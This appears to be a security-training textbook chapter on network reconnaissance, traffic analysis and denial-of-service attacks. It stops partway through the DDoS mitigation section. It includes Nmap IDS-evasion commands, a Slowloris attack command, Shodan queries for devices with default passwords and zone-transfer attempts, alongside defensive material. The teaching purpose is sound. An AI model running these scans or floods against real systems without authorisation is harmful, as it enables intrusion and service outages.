# Chapter 7: Network Attacks and Defense

> **Masterclass Series — Part 4: Network Security**
> Audience: Beginners through Expert Practitioners
> Focus: Cross-platform tools (Kali Linux, BlackArch, Windows where applicable)
> Purpose: Education and Research

---

## Table of Contents

- [7.1 Network Reconnaissance](#71-network-reconnaissance)
- [7.2 Traffic Analysis](#72-traffic-analysis)
- [7.3 Denial of Service (DoS) and DDoS](#73-denial-of-service-dos-and-ddos)
- [7.4 Man-in-the-Middle (MitM) Attacks](#74-man-in-the-middle-mitm-attacks)
- [7.5 Firewalls and IDS/IPS](#75-firewalls-and-idsips)
- [7.6 VPN Security](#76-vpn-security)
- [7.7 Protocol-Specific Attacks](#77-protocol-specific-attacks)
- [Expert Discussion](#expert-discussion)
- [Top 10 Interview Questions with Answers](#top-10-interview-questions-with-answers)

---

## 7.1 Network Reconnaissance

### What It Is

Network reconnaissance is the process of gathering information about a target network before launching an attack. Think of it like a burglar casing a neighborhood before picking a house to rob — they walk the streets, note which houses have dogs, security cameras, lights on timers, and weak locks. In cybersecurity, attackers do the same thing: they map out IP ranges, discover open ports, identify running services, and look for known vulnerabilities before touching anything sensitive.

Reconnaissance divides into two categories:
- **Passive reconnaissance**: Gathering information without ever touching the target. Like reading the newspaper about someone.
- **Active reconnaissance**: Directly probing the target. Like knocking on their door.

---

### 7.1.1 Passive Reconnaissance

Passive recon is the safer approach from an attacker's perspective. No packets reach the target, so there is nothing to log, no firewall to trigger, and no IDS to alert. The attacker pulls data from publicly available sources — DNS records, certificate transparency logs, search engine results, public databases, and OSINT platforms.

#### WHOIS Lookups

WHOIS is a query-response protocol (RFC 3912) that returns information about domain name registrations and IP block assignments. It can reveal registrant contact details, registration/expiry dates, name servers, and registrar information.

```bash
# Basic WHOIS lookup
whois target.com

# WHOIS for an IP address (reveals ASN, netblock owner, ISP)
whois 93.184.216.34

# WHOIS with specific WHOIS server
whois -h whois.arin.net 192.0.2.0
```

What you learn from WHOIS:
- Registrant name and contact email (unless privacy-protected)
- Administrative and technical contacts
- Name servers (NS records) — reveals DNS provider
- Registration and expiry dates — recently registered domains are suspicious
- Registrar — useful for understanding which account controls the domain

Many organizations now use WHOIS privacy protection (GDPR compliance in Europe mandated this), but older registrations and IP WHOIS data often remain unredacted.

#### DNS Enumeration

DNS (Domain Name System) is the internet's phone book. It maps domain names to IP addresses. More importantly for attackers, DNS records reveal enormous amounts of infrastructure information.

```bash
# Query ALL record types for a domain
dig target.com ANY

# Get mail exchanger records (reveals email infrastructure)
host -t mx target.com
dig target.com MX

# Get name server records (reveals DNS hosting provider)
dig target.com NS

# Get text records (SPF, DKIM, DMARC, verification tokens)
dig target.com TXT

# Zone transfer attempt — can dump ALL DNS records if misconfigured
dig axfr @ns1.target.com target.com

# Reverse DNS lookup (IP to hostname)
dig -x 93.184.216.34

# Short output format
dig target.com +short

# Subdomain bruteforce with dnsx
dnsx -d target.com -w /usr/share/wordlists/subdomains.txt

# DNS enumeration with dnsrecon
dnsrecon -d target.com -t std
dnsrecon -d target.com -t brt -D /usr/share/wordlists/subdomains.txt

# DNS enumeration with fierce
fierce --domain target.com
```

DNS record types to understand:

| Record | Purpose | What Attackers Learn |
|--------|----------|---------------------|
| A | IPv4 address mapping | Host IPs |
| AAAA | IPv6 address mapping | IPv6 infrastructure |
| MX | Mail exchange servers | Email infrastructure |
| NS | Name servers | DNS provider |
| TXT | Text records | SPF, DKIM, verification tokens, internal info leaks |
| CNAME | Canonical name (alias) | Internal service names |
| PTR | Reverse lookup | Hostname of an IP |
| SOA | Start of authority | Zone serial number, refresh timers |
| SRV | Service locator | VoIP, XMPP, internal services |

Zone transfers (AXFR) are a critical misconfiguration. When a DNS server is misconfigured to allow zone transfers from any source, an attacker can dump the entire DNS zone — getting every hostname, IP address, and record type in one query. This is essentially a complete map of the target's infrastructure. Properly configured DNS servers restrict zone transfers to authorized secondary name servers only.

#### Certificate Transparency Logs

Certificate Transparency (CT) is a public ledger of all TLS certificates issued by certificate authorities. Originally designed to detect fraudulently issued certificates, it inadvertently became one of the best subdomain enumeration tools available to attackers.

Every time an organization gets an SSL/TLS certificate, the CA logs it to a public CT log (required since 2018). These logs are queryable. You can find every subdomain that has ever received a certificate — including internal systems, staging environments, admin panels, and development servers that were never meant to be public.

```bash
# Query crt.sh for all certificates for a domain
curl "https://crt.sh/?q=target.com&output=json" | jq '.[].name_value' | sort -u

# Get wildcard and subdomains
curl "https://crt.sh/?q=%.target.com&output=json" | jq '.[].name_value' | sort -u

# Using subfinder (aggregates multiple CT log sources)
subfinder -d target.com -all

# Using amass (comprehensive subdomain enumeration)
amass enum -d target.com -passive
```

CT logs reveal:
- All subdomains with certificates (including internal ones)
- Development and staging environments (dev.target.com, staging.target.com)
- Historical subdomains that may still be active
- Third-party services in use (identified by CN in certificate)
- Certificate issuance patterns

#### Shodan, Censys, and FOFA

These are search engines for internet-connected devices. Instead of indexing web page content, they index banner information, certificates, and service fingerprints from regular scans of the entire IPv4 address space (and beyond).

**Shodan** (shodan.io) scans the internet continuously and indexes banners from open ports. Attackers use it to find vulnerable services without scanning directly.

```bash
# Install shodan CLI
pip install shodan
shodan init YOUR_API_KEY

# Search for Apache servers in the US
shodan search "apache" country:US

# Search for a specific target's IP
shodan host 93.184.216.34

# Find ICS/SCADA devices (industrial control systems)
shodan search "Modbus" port:502

# Find default credentials on routers
shodan search "default password" product:router

# Find exposed Elasticsearch instances
shodan search "elasticsearch" port:9200

# Find cameras with default passwords
shodan search "webcamxp" port:8080

# Search for specific vulnerabilities
shodan search "vuln:CVE-2021-44228"  # Log4Shell

# Alert on new hosts for your organization's IP range
shodan alert create myorg 93.184.216.0/24
```

**Censys** (censys.io) is similar to Shodan but with a stronger focus on certificates and a more powerful query language. It is particularly good for certificate-based reconnaissance.

**FOFA** (fofa.info) is a Chinese internet asset search engine, covering infrastructure that Shodan and Censys may not index as thoroughly — particularly Chinese-hosted infrastructure and IoT devices.

What attackers find on these platforms:
- Exposed admin panels (Kibana, phpMyAdmin, Grafana)
- Services running on non-standard ports
- Devices with default credentials
- Software versions with known CVEs
- Internal services accidentally exposed to the internet
- VPN concentrators and remote access portals

#### OSINT on Target Infrastructure

OSINT (Open Source Intelligence) combines multiple passive sources to build a comprehensive picture of the target.

**theHarvester** aggregates email addresses, hostnames, IPs, URLs, and subdomains from multiple public sources.

```bash
# Harvest emails and hosts from Google, Bing, LinkedIn
theHarvester -d target.com -b all

# Specific source
theHarvester -d target.com -b google -l 500

# Save results
theHarvester -d target.com -b all -f output.html
```

**Maltego** is a graphical link analysis and data mining tool that visually maps relationships between domains, IPs, people, organizations, phone numbers, and email addresses. It uses "transforms" to pull data from dozens of sources simultaneously and display the connections graphically.

**Recon-ng** is a full-featured reconnaissance framework modeled after Metasploit. It has a modular architecture where each module pulls from a different OSINT source.

```bash
# Start recon-ng
recon-ng

# In the recon-ng console:
marketplace search domain
marketplace install recon/domains-hosts/google_site_web
modules load recon/domains-hosts/google_site_web
options set SOURCE target.com
run

# View collected hosts
show hosts
```

**LinkedIn and social media** are rich OSINT sources. Employee job titles reveal technology stacks. "Senior AWS DevOps Engineer" suggests the org uses AWS. "Cisco ISE Administrator" reveals network authentication technology. Job postings are particularly revealing — they often list specific software versions, frameworks, and tools in requirements.

---

### 7.1.2 Active Reconnaissance

Active reconnaissance involves directly contacting the target. Packets actually reach the target's systems. This means it can be detected and logged. Active recon provides more accurate, real-time information than passive recon but carries detection risk.

#### Active vs Passive Reconnaissance Flow

```
PASSIVE RECONNAISSANCE (No direct contact)
==========================================

  [Attacker] -----> [Public DNS Servers]
                 -> [WHOIS Database]
                 -> [Shodan/Censys/FOFA]
                 -> [Certificate Transparency Logs]
                 -> [LinkedIn/Social Media]
                 -> [Job Postings / GitHub]
                        |
                        v
              [Intelligence about target]
              (Target has NO visibility)


ACTIVE RECONNAISSANCE (Direct contact)
=======================================

  [Attacker] -----> [Target Network]
                         |
                    [Firewall/IDS]  <-- CAN detect this
                         |
                    [Target Hosts]  <-- Receive probe packets
                         |
                    [Log Files]     <-- Record source IP
                        |
                        v
              [More accurate info]
              (Target MAY detect this)
```

#### Nmap — The Essential Network Scanner

Nmap (Network Mapper) is the most important active reconnaissance tool in existence. Created by Gordon Lyon (Fyodor) in 1997, it is available on Linux, macOS, and Windows. It performs host discovery, port scanning, service version detection, OS fingerprinting, and vulnerability scanning through its scripting engine.

**Understanding the TCP Handshake First**

Before diving into Nmap scan types, you must understand TCP's three-way handshake:

```
Normal TCP Connection:
Client                    Server
  |                         |
  |------- SYN ------------>|   Client says "want to connect"
  |                         |
  |<------ SYN-ACK ---------|   Server says "OK, connect"
  |                         |
  |------- ACK ------------>|   Client says "acknowledged"
  |                         |
  |     [Connection         |
  |      Established]       |
```

Nmap uses variations on this handshake to probe ports.

**SYN Scan (-sS) — The Stealth Scan**

SYN scan (also called "half-open" scan) is the default and most popular Nmap scan. It sends a SYN packet. If the port is open, the target responds with SYN-ACK. Nmap then immediately sends RST (reset) instead of completing the handshake. This means the connection never fully opens, so it may not appear in application logs (only firewall logs).

```
SYN Scan Flow:
Nmap                      Target
  |------- SYN ----------->|
  |<------ SYN-ACK --------|   Port OPEN
  |------- RST ----------->|   Nmap aborts (no full connection)

  |------- SYN ----------->|
  |<------ RST/ACK --------|   Port CLOSED

  |------- SYN ----------->|
  [no response or ICMP]        Port FILTERED (firewall)
```

Requires root/administrator privileges (raw socket access needed).

**Connect Scan (-sT) — The Full Connection Scan**

Connect scan completes the full three-way handshake using the OS's `connect()` system call. No raw sockets needed, so it works without root privileges. However, the full connection is visible in application logs.

```bash
# SYN scan (stealthy, requires root)
sudo nmap -sS target.com

# Connect scan (no root required, more detectable)
nmap -sT target.com
```

**UDP Scan (-sU)**

UDP is stateless — there is no handshake. Nmap sends a UDP packet. If the port is closed, the target typically responds with ICMP "port unreachable." If open, the behavior depends on the application — some respond, many do not. This makes UDP scanning slow and unreliable.

Critical UDP services to always scan: DNS (53), SNMP (161), NTP (123), TFTP (69), DHCP (67/68), mDNS (5353), SSDP (1900).

```bash
# UDP scan (slow — be patient)
sudo nmap -sU -p 53,161,123,69,67,68,5353 target.com

# Combine TCP and UDP
sudo nmap -sS -sU -p T:1-1000,U:53,161,123 target.com
```

**Service and Version Detection (-sV)**

After finding open ports, you want to know what software is actually running there. Version detection sends protocol-specific probes and analyzes responses to identify the service name, version, and sometimes the OS.

```bash
# Version detection
nmap -sV target.com

# Aggressive version detection (more probes, more accurate)
nmap -sV --version-intensity 9 target.com
```

**OS Fingerprinting (-O)**

Operating system detection works by sending a series of unusual TCP/IP packets and analyzing how the target responds. Different OS kernels implement the TCP/IP stack slightly differently — quirks in TCP window sizes, TTL values, IP ID sequences, and responses to unusual flags create a fingerprint.

```bash
# OS detection (requires root)
sudo nmap -O target.com

# More aggressive OS detection
sudo nmap -O --osscan-guess target.com
```

**Script Scanning (-sC and --script)**

The Nmap Scripting Engine (NSE) is one of Nmap's most powerful features. Scripts written in Lua can perform service enumeration, vulnerability detection, exploitation, and more. There are over 600 scripts included with Nmap.

```bash
# Default script scan (safe, common scripts)
nmap -sC target.com

# Run vulnerability detection scripts
nmap --script vuln target.com

# Specific script category
nmap --script "safe and http-*" target.com

# Specific named scripts
nmap --script http-title,http-headers target.com

# SMB enumeration scripts
nmap --script "smb-enum-*" target.com

# SSL/TLS analysis
nmap --script ssl-enum-ciphers -p 443 target.com
```

**Timing Templates (-T0 through -T5)**

Nmap's timing templates control how fast it scans and how aggressive it is. Slower scans are less likely to trigger IDS alerts.

| Template | Name | Behavior |
|----------|------|----------|
| -T0 | Paranoid | 5-minute wait between probes. Very slow, evades most IDS |
| -T1 | Sneaky | 15-second wait between probes. Very slow |
| -T2 | Polite | 0.4 second between probes. Slow, does not overload network |
| -T3 | Normal | Default timing. Reasonable speed |
| -T4 | Aggressive | Faster, assumes reliable network. Recommended for CTFs |
| -T5 | Insane | Very fast, may miss results on slow networks |

**Evasion Techniques**

```bash
# Fragment packets into 8-byte chunks to confuse IDS reassembly
sudo nmap -f target.com

# Use 16-byte fragments
sudo nmap -ff target.com

# Decoy scanning — mix real scan with fake sources
sudo nmap -D RND:10 target.com        # 10 random decoys
sudo nmap -D 10.0.0.1,10.0.0.2,ME target.com  # specific decoys

# Spoof source port (common trick: use port 53 or 80)
sudo nmap --source-port 53 target.com

# Random scan order (less pattern-recognizable)
nmap --randomize-hosts -iL targets.txt

# Slow down timing to avoid rate-based IDS
sudo nmap -T1 --scan-delay 5s target.com

# Set minimum packet rate (balance speed vs stealth)
sudo nmap --min-rate 100 target.com
```

**Full Comprehensive Scans**

```bash
# Full port scan with version detection, OS, scripts (common pentest approach)
sudo nmap -sS -sV -O -sC -p- --min-rate 5000 -T4 target.com -oA scan_results

# All port discovery, then targeted version scan
sudo nmap -p- --min-rate 10000 target.com -oG allports.txt
sudo nmap -sV -sC -p $(grep open allports.txt | cut -d/ -f1 | tr '\n' ',') target.com

# Aggressive scan (combines -sV -sC -O --traceroute)
sudo nmap -A target.com

# Vulnerability scan
sudo nmap --script vuln target.com

# UDP important ports
sudo nmap -sU -p 53,161,123 target.com
```

**Nmap Output Formats**

```bash
# Normal output to file
nmap target.com -oN normal.txt

# XML output (parseable by other tools)
nmap target.com -oX results.xml

# Grepable output
nmap target.com -oG grep.txt

# All formats at once
nmap target.com -oA all_formats
```

#### Masscan — Internet-Scale Port Scanner

Masscan is faster than Nmap — it can scan the entire IPv4 internet in under 6 minutes at 10 million packets per second. It uses its own TCP/IP stack (no OS stack), allowing raw packet transmission at line speed.

```bash
# Scan all ports at high rate
sudo masscan -p1-65535 target.com --rate=100000

# Scan specific ports across a range
sudo masscan -p80,443,22,8080 10.0.0.0/8 --rate=1000000

# Save results
sudo masscan -p1-65535 target.com --rate=100000 -oX masscan_results.xml

# Exclude specific IPs
sudo masscan -p80 10.0.0.0/8 --rate=100000 --excludefile exclude.txt
```

Masscan is typically used for initial wide-area discovery. Its results are then fed into Nmap for detailed service fingerprinting.

#### Service Enumeration and Banner Grabbing

Banner grabbing extracts the identification string a service sends when you connect. Many services announce their software name, version, and sometimes OS.

```bash
# Netcat banner grabbing
nc -nv target.com 80
# Then type: HEAD / HTTP/1.0 [press Enter twice]

nc -nv target.com 22    # SSH banner
nc -nv target.com 25    # SMTP banner
nc -nv target.com 21    # FTP banner

# HTTP headers (includes Server, X-Powered-By headers)
curl -I http://target.com
curl -v http://target.com 2>&1 | head -30

# Telnet for banner grabbing
telnet target.com 25

# Using openssl for HTTPS
openssl s_client -connect target.com:443 -quiet
```

---

## 7.2 Traffic Analysis

### What It Is

Traffic analysis is the interception, capture, and examination of network packets to extract meaningful information. Think of it like a postal worker secretly opening and reading mail as it passes through the sorting facility. The mail (network packets) passes through a point, and someone with access to that point can examine everything inside — unless the mail is in a sealed, tamper-evident envelope (encryption).

---

### 7.2.1 Packet Capture with tcpdump and Wireshark

#### tcpdump — Command-Line Packet Capture

tcpdump is available on every Linux and macOS system and can be installed on Windows (via WinPcap/Npcap). It captures network traffic and either displays it in real time or writes it to a .pcap file.

```bash
# Capture all traffic on eth0, write to file
tcpdump -i eth0 -w capture.pcap

# Capture with timestamps, no hostname resolution
tcpdump -i eth0 -tttt -n -w capture.pcap

# Capture HTTP traffic and show ASCII content
tcpdump -i eth0 port 80 -A

# Capture only traffic to/from specific IP
tcpdump -i eth0 host 192.168.1.100 -w target.pcap

# Capture DNS traffic
tcpdump -i eth0 port 53

# Capture SMTP (email) traffic
tcpdump -i eth0 port 25 -A

# Capture all traffic except SSH (avoid capturing own session)
tcpdump -i eth0 not port 22 -w capture.pcap

# Read from pcap file
tcpdump -r capture.pcap

# Capture first 100 packets then stop
tcpdump -i eth0 -c 100 -w capture.pcap

# Verbose output
tcpdump -i eth0 -v port 80

# Capture traffic between two hosts
tcpdump -i eth0 src 192.168.1.5 and dst 10.0.0.1
```

#### Wireshark — GUI Packet Analysis

Wireshark is the industry standard for deep packet analysis. It supports hundreds of protocols, has powerful filtering, can follow TCP streams, and can reconstruct files from network captures.

**Key Wireshark Display Filters:**

```
# HTTP requests only
http.request

# Specific HTTP methods
http.request.method == "POST"

# TCP SYN packets (connection attempts)
tcp.flags.syn == 1 and tcp.flags.ack == 0

# DNS queries
dns

# DNS queries for specific domain
dns.qry.name contains "target.com"

# Specific source IP
ip.src == 192.168.1.100

# Traffic between two hosts
ip.addr == 192.168.1.100 and ip.addr == 10.0.0.1

# Credentials in cleartext (FTP)
ftp.request.command == "PASS"

# SMTP cleartext credentials
smtp.req.parameter

# Telnet data
telnet

# TLS handshake only
tls.handshake

# Find large packets (possible data exfiltration)
frame.len > 1400

# TCP retransmissions (network issues)
tcp.analysis.retransmission
```

**Following TCP Streams in Wireshark:**

Right-click on any packet > "Follow" > "TCP Stream." This reassembles the full conversation between two hosts. For unencrypted protocols, this shows the complete human-readable exchange — usernames, passwords, web page content, email bodies.

#### Packet Capture Position in the Network

```
Where to Place Packet Capture:

Internal Network                  External Network
     |                                  |
[Workstations]                    [Internet]
     |                                  |
     |--- [Switch] ---|                 |
                      |                 |
             [Capture Point A] <-- Best for LAN traffic
                      |
                 [Firewall]
                      |
             [Capture Point B] <-- Between firewall and ISP
                      |
                 [ISP Router]
                      |
                 [Internet]


SPAN Port / Port Mirroring:
[Switch]
  |-- Port 1 --> [Workstation A]  |
  |-- Port 2 --> [Workstation B]  |--> Mirror all traffic
  |-- Port 3 --> [Workstation C]  |
  |
  |-- SPAN Port --> [Capture Device]  (sees ALL switch traffic)
```

---

### 7.2.2 What Attackers Look For

In unencrypted protocol captures, attackers look for:

**Credentials in Cleartext:**
- FTP: `USER username` and `PASS password` visible in plaintext
- Telnet: complete session including username/password visible
- HTTP Basic Auth: base64-encoded credentials in `Authorization` header (trivially decoded)
- SMTP AUTH: credentials in SMTP sessions
- SNMP: community strings (effectively passwords) in plaintext
- POP3/IMAP: mail credentials if not using TLS

**Session Tokens:**
- HTTP session cookies in unencrypted sessions
- API keys in HTTP headers or URLs
- OAuth tokens in cleartext

**Sensitive Data:**
- Credit card numbers in unencrypted web form submissions
- Medical records in cleartext HL7 traffic
- Database queries in cleartext MySQL (port 3306) or PostgreSQL (port 5432) traffic

**Example of credential theft in a packet capture — what FTP looks like:**

```
220 FTP Server Ready
USER johndoe
331 Password required for johndoe
PASS SuperSecret123!
230 User johndoe logged in
CWD /confidential/
250 CWD command successful
```

An attacker capturing this traffic gets the username and password in full. No cracking required.

---

### 7.2.3 Network Forensics

Network forensics reconstructs events from packet captures to understand what happened during an incident.

**File Carving with NetworkMiner:**
NetworkMiner passively captures and reassembles files transferred over the network. It can extract images, documents, executables, and certificates from pcap files automatically.

**Zeek (formerly Bro):**
Zeek is not a packet capture tool — it is a network analysis framework. It processes packets and writes structured log files for each protocol (HTTP, DNS, FTP, SSL, etc.). These logs are much easier to analyze than raw pcap files.

```bash
# Process pcap file with Zeek
zeek -r capture.pcap

# View HTTP log
cat http.log | zeek-cut ts id.orig_h id.resp_h uri method

# View DNS log
cat dns.log | zeek-cut ts id.orig_h query answers

# View SSL log
cat ssl.log | zeek-cut ts id.orig_h id.resp_h server_name
```

---

### 7.2.4 Encrypted Traffic Analysis — JA3/JA3S Fingerprinting

Even when traffic is encrypted with TLS, you cannot read the content — but you can still fingerprint the software making the connection. JA3 fingerprinting analyzes the TLS ClientHello message, which is sent in plaintext before encryption begins.

**What JA3 Is:**

The TLS ClientHello message advertises the client's capabilities: which cipher suites it supports, which TLS extensions it uses, which elliptic curves it prefers, and which compression methods it supports. Different software (browsers, malware, Python scripts) make different choices about what to advertise, creating a fingerprint.

JA3 concatenates these fields in a specific order and takes an MD5 hash:
- TLS version
- Cipher suites (in offered order)
- Extensions (in offered order)
- Elliptic curves
- Elliptic curve point formats

```
JA3 = MD5(SSLVersion,Ciphers,Extensions,EllipticCurves,EllipticCurvePointFormats)
```

**JA3 in Wireshark:**

Wireshark can compute and display JA3 fingerprints. The `ja3` field appears in TLS dissection.

**JA3 Database:**

A community-maintained database at https://ja3er.com maps JA3 hashes to known software. Many malware families have consistent JA3 fingerprints because the malware author did not customize the TLS stack. For example:
- Cobalt Strike beacons have well-known JA3 hashes
- Common RATs (Remote Access Trojans) often have consistent fingerprints
- Metasploit's Meterpreter has a distinctive fingerprint

**JA3S** is the server-side equivalent — it fingerprints TLS ServerHello messages. Together, JA3 and JA3S can fingerprint a client-server pair.

---

### 7.2.5 Detecting Network Anomalies

**DNS Tunneling:**
Attackers can tunnel arbitrary data through DNS queries. DNS exfiltration encodes stolen data as subdomains of a controlled domain. Detection indicators:
- Unusually long DNS hostnames (normal hostnames rarely exceed 50 characters; DNS tunneling may use 200+ character queries)
- High frequency of DNS queries to a single domain
- DNS queries for non-existent TLDs or unusual patterns
- Large DNS response sizes for normal-looking queries
- Base64-encoded strings in DNS subdomains

```bash
# Zeek-based DNS tunneling detection (flag long query names)
cat dns.log | awk '{print length($9), $9}' | sort -rn | head -20
```

**Beaconing Detection (C2 Traffic):**
Malware that communicates with a Command and Control server often does so at regular intervals (beaconing). Detection indicators:
- Connections to external hosts at regular intervals (every 5 minutes, every hour)
- Same byte count in repeated connections
- Connections at off-hours (3am connections from a workstation are suspicious)
- Long-duration connections with minimal data transfer (keep-alive beacons)

**Data Exfiltration:**
- Large outbound data transfers, especially at unusual hours
- Transfers to unusual geographic destinations
- Use of uncommon protocols for outbound traffic (ICMP tunneling, DNS tunneling)
- Encrypted uploads to cloud storage services during off-hours

---

## 7.3 Denial of Service (DoS) and DDoS

### What It Is

Denial of Service (DoS) attacks aim to make a system, network, or service unavailable to its legitimate users by overwhelming it with traffic, consuming its resources, or exploiting a vulnerability that crashes it. The analogy: imagine a mob of thousands of fake customers flooding a store so genuine customers cannot get in.

**DoS vs DDoS:**
- **DoS**: Single attacker, single source. Easier to block (just block the one IP).
- **DDoS (Distributed DoS)**: Thousands or millions of compromised machines (a botnet) all attack simultaneously. Traffic comes from IPs all over the world — blocking individual IPs is futile.

```
DDoS Attack Topology:

[Attacker C2 Server]
         |
    [Instructions]
    /      |      \
[Bot 1] [Bot 2] [Bot N]  (compromised machines worldwide)
    \      |      /
     \     |     /
      \    |    /
       [Victim]   <-- overwhelmed by traffic from all bots
```

---

### 7.3.1 Volumetric Attacks — Overwhelming Bandwidth

Volumetric attacks flood the victim's internet connection with more traffic than it can handle. Even if the servers are fine, the upstream pipe is saturated.

#### UDP Flood

Send massive numbers of UDP packets to random ports. The victim's OS must process each packet, check if anything is listening on that port, and send ICMP "port unreachable" responses. At high volumes, this exhausts CPU and bandwidth.

#### ICMP Flood (Ping Flood)

Overwhelm the victim with ICMP Echo Request packets. The victim must respond to each one with ICMP Echo Reply, consuming CPU and bandwidth.

#### DNS Amplification Attack

**What it is:** The attacker exploits open DNS resolvers as amplifiers. DNS can return responses 70x larger than the query.

**Simple analogy:** Imagine calling a library and saying "Please send 70 books to my neighbor's address" — you make one small call, they do massive work sending books to someone else.

**How it works technically:**

1. Attacker spoofs victim's IP as the source address in DNS queries
2. Attacker sends small DNS queries (typically `ANY` record type) to open DNS resolvers worldwide
3. Open resolvers send large responses to the victim's IP (not the attacker's)
4. Victim receives massive DNS traffic they never requested

```bash
# This query returns a large response (legitimate use, shows amplification)
dig ANY isc.org @8.8.8.8
# Attacker spoofs source=victim_ip when sending this to open resolvers
```

**Amplification Attack Flow:**

```
AMPLIFICATION ATTACK FLOW:

[Attacker]
    |
    | Sends 60-byte DNS query
    | Source IP = VICTIM's IP (spoofed)
    |
    v
[Open DNS Resolvers worldwide]
    |
    | Send 4000-byte DNS response
    | Destination = VICTIM's IP
    | (because victim's IP was in the source field)
    |
    v
[VICTIM]  <-- receives 4000-byte packets from thousands of resolvers
              for each 60-byte query attacker sent
              Amplification factor = 4000/60 = ~67x

Real numbers:
- Attacker sends 1 Gbps of spoofed queries
- Amplification factor: ~67x
- Victim receives: ~67 Gbps
- Most internet connections cannot handle this
```

**Defenses:** BCP38 (network ingress filtering prevents IP spoofing), disabling recursive DNS on authoritative servers, rate-limiting DNS responses.

#### NTP Amplification — CVE-2013-5211

The Network Time Protocol has a legacy debugging command called `monlist` that returns the last 600 hosts that connected to the NTP server. This response can be 556x larger than the query, making it one of the most powerful amplification vectors known.

The vulnerability (CVE-2013-5211) was in ntpd before version 4.2.7p26. The fix was to disable the `monlist` command. By 2014, this attack vector was used in some of the largest DDoS attacks recorded at the time (exceeding 400 Gbps).

#### Memcached Amplification — CVE-2018-1000115

Memcached is a distributed memory caching system that inadvertently supports UDP on port 11211. In 2018, researchers discovered it could be used as an amplification vector with an amplification factor of up to 51,000x — the highest ever recorded.

An attacker sends a small UDP `get` request (15 bytes) to Memcached servers exposed to the internet. The server responds with cached data that may be megabytes in size. The February 2018 GitHub DDoS attack (1.35 Tbps) and an unnamed US service provider attack (1.7 Tbps) both used Memcached amplification.

CVE-2018-1000115 led to cloud providers and ISPs blocking UDP port 11211 at their edges. The fix is to never expose Memcached's UDP port to the internet.

---

### 7.3.2 Protocol Attacks — Exploiting Protocol Weaknesses

#### SYN Flood

SYN flood exploits the TCP three-way handshake. The server must allocate resources (memory in its SYN queue) for each incoming SYN packet, awaiting the final ACK that completes the connection. If that ACK never comes, the half-open connection sits in the queue until a timeout (typically 75 seconds).

An attacker floods the server with SYN packets (often with spoofed source IPs) without ever completing the handshake. The SYN queue fills up. Legitimate connections cannot be accepted. The server appears down to real users.

```
SYN FLOOD ATTACK:

Normal connection:               SYN Flood:
Client -> Server: SYN            Attacker -> Server: SYN (x10000)
Server -> Client: SYN-ACK        Server -> Dead IP: SYN-ACK (never answered)
Client -> Server: ACK            Server SYN queue: [FULL]
[Connected]                      Legitimate users: Connection refused

Server SYN Queue (normal):       Server SYN Queue (under attack):
+-----------+                    +---------------------------+
| Entry 1   |  (2-3 entries)     | Fake SYN 1  (waiting...) |
+-----------+                    | Fake SYN 2  (waiting...) |
                                 | Fake SYN 3  (waiting...) |
                                 | ...         (10000 more) |
                                 | QUEUE FULL               |
                                 +---------------------------+
```

**SYN Cookies — The Defense:**

SYN cookies are a server-side defense mechanism (RFC 4987) that avoids storing state for half-open connections. Instead of allocating memory for each SYN, the server encodes the connection parameters (source/dest IP, ports, timestamp) into the initial sequence number (ISN) of the SYN-ACK response using a cryptographic hash.

If the client is legitimate, it will send an ACK containing this sequence number + 1. The server can decode the ISN to recover the original connection parameters and only then allocates state. If no ACK arrives, the server has spent no memory — there was nothing to store.

SYN cookies are now enabled by default in Linux (`net.ipv4.tcp_syncookies = 1`).

#### ACK/RST Flood and Smurf Attack

ACK floods send massive numbers of ACK packets to the victim, exploiting the fact that the receiving host must process each one (checking if it matches an existing connection). RST floods terminate legitimate connections by injecting forged RST packets.

The Smurf attack (largely historical, mostly patched) sent ICMP echo requests to broadcast addresses with the victim's IP spoofed as source — every host on the subnet would reply to the victim simultaneously.

---

### 7.3.3 Application Layer Attacks (Layer 7)

Layer 7 attacks are the hardest to defend against because the attack traffic is syntactically legitimate. A firewall or IDS cannot simply drop it based on protocol headers — the HTTP request is valid, it just comes in extremely high volumes or uses protocol features in abusive ways.

#### HTTP Flood

An HTTP flood sends massive numbers of HTTP GET or POST requests to a target web server. Each request looks legitimate. The server must process each one — potentially querying databases, rendering templates, calling external APIs. This consumes CPU, memory, and database connections.

Unlike volumetric attacks, HTTP floods can be devastating even with modest bandwidth because the server does significant work for each request.

Defense: rate limiting per IP, CAPTCHAs, behavioral analysis (detect bots by user agent, click patterns, etc.).

#### Slowloris — The Connection Exhaustion Attack

**What it is:** Slowloris keeps HTTP connections to a server open indefinitely by sending partial HTTP requests, slowly, one byte at a time.

**Simple analogy:** Imagine calling a business and putting them on hold forever — you are using up a phone line while not doing anything useful. Do this with all their phone lines simultaneously, and no legitimate caller can get through.

**How it works technically:**

Apache and most web servers have a maximum number of simultaneous connections they can handle. Slowloris opens connections to the server and sends an HTTP request header, but never completes it. It sends one header line every few seconds — just enough to keep the connection alive and prevent timeout. Each incomplete connection holds a slot in the server's connection pool.

With enough Slowloris connections, the entire connection pool is exhausted, and legitimate users get "connection refused."

```bash
# Slowloris attack (for authorized testing only)
slowloris target.com -p 80 -s 500  # 500 simultaneous connections
```

Why it is difficult to defend:
- The traffic rate is very low (each connection sends almost nothing)
- The connections look legitimate initially
- Rate limiting by IP helps but botnets use many IPs
- Defense: use nginx (handles slow connections better than Apache), configure aggressive connection timeouts, use a CDN/WAF in front

#### RUDY (R-U-Dead-Yet?)

Similar to Slowloris but targets POST requests. The attacker sends an HTTP POST request with a very large `Content-Length` header, then delivers the body at an extremely slow rate (one byte per minute). The server must wait for the complete POST body before processing the request, tying up the connection slot.

#### ReDoS — Regular Expression Denial of Service

**What it is:** Catastrophic backtracking in regex engines causes exponential CPU consumption.

**Simple analogy:** Asking someone to count all possible ways to rearrange a 50-piece puzzle — the computational work explodes exponentially.

**How it works:** Many regex engines use backtracking algorithms. Certain patterns, when applied to specially crafted inputs, cause the regex engine to explore an exponentially large number of possible matches before giving up.

The classic example: the pattern `(a+)+` on the input `aaaaaaaaaaaaaab` (N 'a's followed by a 'b'). The number of ways to partition N 'a's into groups grows exponentially with N. The regex engine tries all possibilities, causing the process to hang.

**Real CVEs:** Node.js, Python, Ruby, and Java have all had ReDoS vulnerabilities in their standard libraries or web frameworks. CVE-2017-16021 (node-uuid), CVE-2021-3749 (axios), and many others.

Defense: use a regex engine with linear-time guarantees (Google's RE2), add timeouts around regex operations, validate the regex itself with tools like regexploit.

---

### 7.3.4 DDoS Mitigation Techniques

**CDN Scrubbing (Cloudflare, Akamai, Arbor):**
